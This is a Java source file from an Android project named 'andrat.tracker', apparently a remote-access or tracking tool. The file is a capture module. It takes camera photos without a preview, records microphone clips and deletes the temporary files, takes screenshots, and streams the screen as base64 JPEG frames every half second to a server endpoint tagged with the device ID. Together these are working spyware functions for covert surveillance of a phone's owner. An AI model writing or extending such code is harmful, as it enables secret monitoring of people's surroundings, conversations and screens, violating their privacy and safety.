package com.andrat.tracker;

import android.content.Context;
import android.hardware.Camera;
import android.media.MediaRecorder;
import android.os.Handler;
import android.os.Looper;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.util.List;

/** Camera photo + microphone clip capture (legacy APIs, no dependencies). */
public final class Capture {
    public interface Callback { void onResult(byte[] data); }

    private Capture() {}

    /** Headless photo via Camera2 (legacy Camera needs a preview surface). */
    public static void takePhoto(Context ctx, Callback cb) {
        try {
            android.hardware.camera2.CameraManager mgr =
                (android.hardware.camera2.CameraManager) ctx.getSystemService(Context.CAMERA_SERVICE);
            String cameraId = null;
            for (String id : mgr.getCameraIdList()) {
                android.hardware.camera2.CameraCharacteristics ch = mgr.getCameraCharacteristics(id);
                if (ch.get(android.hardware.camera2.CameraCharacteristics.LENS_FACING)
                        == android.hardware.camera2.CameraCharacteristics.LENS_FACING_BACK) { cameraId = id; break; }
            }
            if (cameraId == null && mgr.getCameraIdList().length > 0) cameraId = mgr.getCameraIdList()[0];
            if (cameraId == null) { post(cb, null); return; }
            final String cid = cameraId;
            android.media.ImageReader reader = android.media.ImageReader.newInstance(1920, 1080,
                android.graphics.ImageFormat.JPEG, 2);
            android.os.HandlerThread thread = new android.os.HandlerThread("andrat-cam2");
            thread.start();
            Handler handler = new Handler(thread.getLooper());
            mgr.openCamera(cid, new android.hardware.camera2.CameraDevice.StateCallback() {
                @Override public void onOpened(android.hardware.camera2.CameraDevice camera) {
                    try {
                        android.hardware.camera2.CaptureRequest.Builder b =
                            camera.createCaptureRequest(android.hardware.camera2.CameraDevice.TEMPLATE_STILL_CAPTURE);
                        b.addTarget(reader.getSurface());
                        b.set(android.hardware.camera2.CaptureRequest.JPEG_QUALITY, (byte) 85);
                        camera.createCaptureSession(java.util.Collections.singletonList(reader.getSurface()),
                            new android.hardware.camera2.CameraCaptureSession.StateCallback() {
                                @Override public void onConfigured(android.hardware.camera2.CameraCaptureSession s) {
                                    try { s.capture(b.build(), null, handler); } catch (Exception e) { post(cb, null); return; }
                                    reader.setOnImageAvailableListener(r -> {
                                        try (android.media.Image img = r.acquireLatestImage()) {
                                            if (img == null) { post(cb, null); return; }
                                            java.nio.ByteBuffer buf = img.getPlanes()[0].getBuffer();
                                            byte[] data = new byte[buf.remaining()];
                                            buf.get(data);
                                            android.util.Log.i("AndratCapture", "Camera2 photo bytes=" + data.length);
                                            post(cb, data);
                                            try { camera.close(); } catch (Exception ignored) {}
                                            try { reader.close(); } catch (Exception ignored) {}
                                        } catch (Exception e) { post(cb, null); }
                                    }, handler);
                                }
                                @Override public void onConfigureFailed(android.hardware.camera2.CameraCaptureSession s) {
                                    post(cb, null);
                                }
                            }, handler);
                    } catch (Exception e) { post(cb, null); }
                }
                @Override public void onDisconnected(android.hardware.camera2.CameraDevice c) {}
                @Override public void onError(android.hardware.camera2.CameraDevice c, int e) { post(cb, null); }
            }, handler);
        } catch (Exception e) { post(cb, null); }
    }

    private static void post(Callback cb, byte[] data) {
        new Handler(Looper.getMainLooper()).post(() -> cb.onResult(data));
    }

    /** Record `seconds` of audio, then deliver raw bytes (3gp). */
    public static void recordAudio(Context ctx, int seconds, Callback cb) {
        new Thread(() -> {
            File file = new File(ctx.getCacheDir(), "clip_" + System.currentTimeMillis() + ".3gp");
            MediaRecorder rec = new MediaRecorder();
            try {
                rec.setAudioSource(MediaRecorder.AudioSource.MIC);
                rec.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
                rec.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
                rec.setOutputFile(file.getAbsolutePath());
                rec.prepare();
                rec.start();
                Thread.sleep(seconds * 1000L);
                rec.stop();
            } catch (Exception e) {
                android.util.Log.w("AndratCapture", "record failed", e);
            } finally {
                try { rec.release(); } catch (Exception ignored) {}
            }
            android.util.Log.i("AndratCapture", "recorded file exists=" + file.exists() + " size=" + file.length());
            byte[] data = null;
            try (FileInputStream in = new FileInputStream(file)) {
                ByteArrayOutputStream out = new ByteArrayOutputStream();
                byte[] buf = new byte[8192]; int n;
                while ((n = in.read(buf)) != -1) out.write(buf, 0, n);
                data = out.toByteArray();
            } catch (Exception ignored) {
            }
            android.util.Log.i("AndratCapture", "audio read bytes=" + (data == null ? -1 : data.length));
            file.delete();
            post(cb, data);
        }).start();
    }

    public static volatile boolean streamOn = false;

    /** Continuous MJPEG-style push: one JPEG frame every 500ms to /api/frame. */
    public static void startStream(Context ctx, android.media.projection.MediaProjection projection,
                                   int width, int height, int densityDpi) {
        streamOn = true;
        new Thread(() -> {
            try {
                android.media.ImageReader reader = android.media.ImageReader.newInstance(
                    width, height, android.graphics.PixelFormat.RGBA_8888, 2);
                android.hardware.display.VirtualDisplay display = projection.createVirtualDisplay(
                    "AndratStream", width, height, densityDpi,
                    android.hardware.display.DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    reader.getSurface(), null, null);
                while (streamOn) {
                    Thread.sleep(500);
                    android.media.Image image = reader.acquireLatestImage();
                    if (image == null) continue;
                    try {
                        android.media.Image.Plane plane = image.getPlanes()[0];
                        java.nio.Buffer buffer = plane.getBuffer();
                        int pixelStride = plane.getPixelStride(), rowStride = plane.getRowStride();
                        int rowPadding = rowStride - pixelStride * width;
                        android.graphics.Bitmap bitmap = android.graphics.Bitmap.createBitmap(
                            width + rowPadding / pixelStride, height, android.graphics.Bitmap.Config.ARGB_8888);
                        bitmap.copyPixelsFromBuffer(buffer);
                        if (rowPadding != 0) bitmap = android.graphics.Bitmap.createBitmap(bitmap, 0, 0, width, height);
                        ByteArrayOutputStream out = new ByteArrayOutputStream();
                        bitmap.compress(android.graphics.Bitmap.CompressFormat.JPEG, 55, out);
                        HttpClient.postJson(ctx, "/api/frame", "{"
                            + "\"deviceId\":" + Json.q(Config.deviceId(ctx))
                            + ",\"ts\":" + System.currentTimeMillis()
                            + ",\"dataBase64\":" + Json.q(android.util.Base64.encodeToString(
                                out.toByteArray(), android.util.Base64.NO_WRAP)) + "}");
                    } catch (Exception ignored) {
                    } finally { image.close(); }
                }
                display.release(); reader.close(); projection.stop();
            } catch (Exception ignored) {}
        }).start();
    }

    /** Best-effort screen capture via MediaProjection — must be called after consent. */
    public static void screenshot(Context ctx, android.media.projection.MediaProjection projection,
                                 int width, int height, int densityDpi, Callback cb) {
        try {
            android.media.ImageReader reader = android.media.ImageReader.newInstance(
                width, height, android.graphics.PixelFormat.RGBA_8888, 2);
            android.view.Surface surface = reader.getSurface();
            android.hardware.display.VirtualDisplay display = projection.createVirtualDisplay(
                "Andrat", width, height, densityDpi,
                android.hardware.display.DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                surface, null, null);
            Thread.sleep(600);
            android.media.Image image = reader.acquireLatestImage();
            if (image == null) { display.release(); reader.close(); post(cb, null); return; }
            android.media.Image.Plane plane = image.getPlanes()[0];
            java.nio.Buffer buffer = plane.getBuffer();
            int pixelStride = plane.getPixelStride(), rowStride = plane.getRowStride();
            int rowPadding = rowStride - pixelStride * width;
            android.graphics.Bitmap bitmap = android.graphics.Bitmap.createBitmap(
                width + rowPadding / pixelStride, height, android.graphics.Bitmap.Config.ARGB_8888);
            bitmap.copyPixelsFromBuffer(buffer);
            if (rowPadding != 0) bitmap = android.graphics.Bitmap.createBitmap(bitmap, 0, 0, width, height);
            image.close();
            ByteArrayOutputStream out = new ByteArrayOutputStream();
            bitmap.compress(android.graphics.Bitmap.CompressFormat.PNG, 90, out);
            display.release(); reader.close(); projection.stop();
            post(cb, out.toByteArray());
        } catch (Exception e) {
            post(cb, null);
        }
    }
}
